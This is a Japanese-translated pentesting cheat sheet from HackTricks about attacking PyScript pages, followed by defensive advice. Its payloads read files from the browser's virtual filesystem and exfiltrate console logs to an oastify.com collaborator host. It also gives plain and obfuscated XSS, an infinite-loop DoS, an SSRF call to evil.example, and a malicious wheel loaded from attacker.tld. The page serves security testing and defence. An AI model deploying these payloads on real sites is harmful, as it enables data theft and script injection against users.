# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-ガイド"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>PyScript ペンテストガイド

PyScript は、Python を HTML に統合するために開発された新しいフレームワークであり、HTML と併用できます。このチートシートでは、ペネトレーションテストで PyScript を使用する方法を紹介します。

### <span class="translation-source-anchor" id="emscripten仮想メモリfilesystemからのファイルのdump--retrieval"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Emscripten 仮想メモリファイルシステムからファイルをダンプ／取得する:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
コード:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

結果：

![PyScript ペンテストガイド - Emscripten 仮想メモリファイルシステムからのファイルのダンプ／取得: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="emscripten-仮想メモリファイルシステムの-oob-data-exfiltrationconsole-monitoring"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Emscripten 仮想メモリファイルシステムの OOB データ窃取（コンソール監視）](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
コード:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

結果:

![Emscripten仮想メモリファイルシステムからのファイルのダンプ／取得 - Emscripten仮想メモリファイルシステムのOOBデータ流出（コンソール監視）：クロスサイトスクリプティング...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scriptingordinary"></span><span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>クロスサイトスクリプティング（通常）

コード:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

結果:

![Emscripten仮想メモリファイルシステムのOOBデータ窃取（コンソール監視）- クロスサイトスクリプティング（通常）：クロスサイトスクリプティング（Python難読化）](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>クロスサイトスクリプティング（Python難読化）

コード:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

結果:

![クロスサイトスクリプティング（通常）- クロスサイトスクリプティング（Pythonによる難読化）: print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>クロスサイトスクリプティング（JavaScriptによる難読化）

コード:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Result:

![クロスサイトスクリプティング（Python難読化）- クロスサイトスクリプティング（JavaScript難読化）：DoS攻撃（無限ループ）](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-無限ループ"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS攻撃（無限ループ）

コード:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

結果:

![クロスサイトスクリプティング（JavaScriptの難読化）- DoS攻撃（無限ループ）:...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="新たな脆弱性とtechniques2023-2025"></span><span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>新たな脆弱性とテクニック（2023-2025）

### <span class="translation-source-anchor" id="server-side-request-forgery-via-制御されていないリダイレクトcve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>制御されていないリダイレクトを介したサーバーサイドリクエストフォージェリ（CVE-2025-50182）

`urllib3 >= 2.2.0, < 2.5.0` は、Pyodideのブラウザトランスポートで使用された場合、リクエストパラメーターの `redirect` と `retries` を無視します。攻撃者がターゲットURLに影響を与えられる場合、コードはurllib3にリダイレクトを無効にするよう指定していても、クロスドメインのリダイレクトをたどる可能性があり、SSRF対策を損なうおそれがあります。<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Node.js 向けに `urllib3 >= 2.5.0` へアップグレードしてください。ただし、ブラウザーでリダイレクトを無効にするために urllib3 に依存せず、リクエストを行う前に送信先を検証するか、許可リストに登録してください。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="任意のパッケージ読み込みと-supply-chain-attacks"></span><span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>任意のパッケージ読み込みとサプライチェーン攻撃

PyScript の Pyodide 設定では、`packages` に任意の wheel URL を指定できます。攻撃者がその設定を変更または注入できる場合、その後の import によって、被害者のブラウザーで攻撃者が制御する Python コードが実行される可能性があります。<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide は、パッケージの WebAssembly ビルドなしで、任意の URL から pure-Python wheel をインストールできます。<sup>[[6]](#references)</sup> この設定は開発者が管理し、パッケージ名または URL を完全一致で許可リストに登録し、ビルド時またはデプロイ時にリモート wheel のダイジェストを検証してください。

### <span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>出力のサニタイズの変更（2023年以降）

* レガシーな例で使用されている 2022.05.1 の実装では、`print()` は HTML エスケープせずに `text/plain` 出力を書き込むため、XSS の脆弱性があります。<sup>[[8]](#references)</sup>
* 現在の `display()` ヘルパーは、プレーン文字列の HTML を**デフォルトでエスケープ**します。生のマークアップは `pyscript.HTML()` でラップする必要があります。<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

`display()`を使用して信頼できない入力を表示し、信頼できない文字列を`HTML()`に渡さないでください。<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>防御のベストプラクティス

* **パッケージを最新の状態に保つ** – Node.jsでは`urllib3 >= 2.5.0`を使用し、ブラウザーのリダイレクトに関する前提は別途確認してください。<sup>[[4]](#references)</sup>
* **パッケージソースを制限する** – PyPIの名前または信頼できる正確なURLを許可リストに登録し、ビルド時またはデプロイ時にリモートのwheelのダイジェストを検証してください。<sup>[[5]](#references)[[6]](#references)</sup>
* **Content Security Policyを強化する** – インラインJavaScript（`script-src 'self' 'sha256-…'`）を禁止し、挿入された`<script>`ブロックが実行されないようにしてください。
* **ユーザーが指定した`<py-script>` / `<script type="py">`タグを禁止する** – HTMLをほかのユーザーに返す前に、サーバー上でサニタイズしてください。
* **ワーカーを分離する** – ワーカーからDOMへの同期アクセスが不要な場合は、`sync_main_only`フラグを有効にして、`SharedArrayBuffer`とそれに伴うCORSヘッダーの要件を回避してください。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [PyScript組み込み機能のドキュメント – `display`と`HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - 脆弱性連鎖の技法（PyScript）](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [urllib3セキュリティ勧告 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [PyScript設定ドキュメント – パッケージと`sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – パッケージの読み込み](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 `pyscript.py`の実装](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
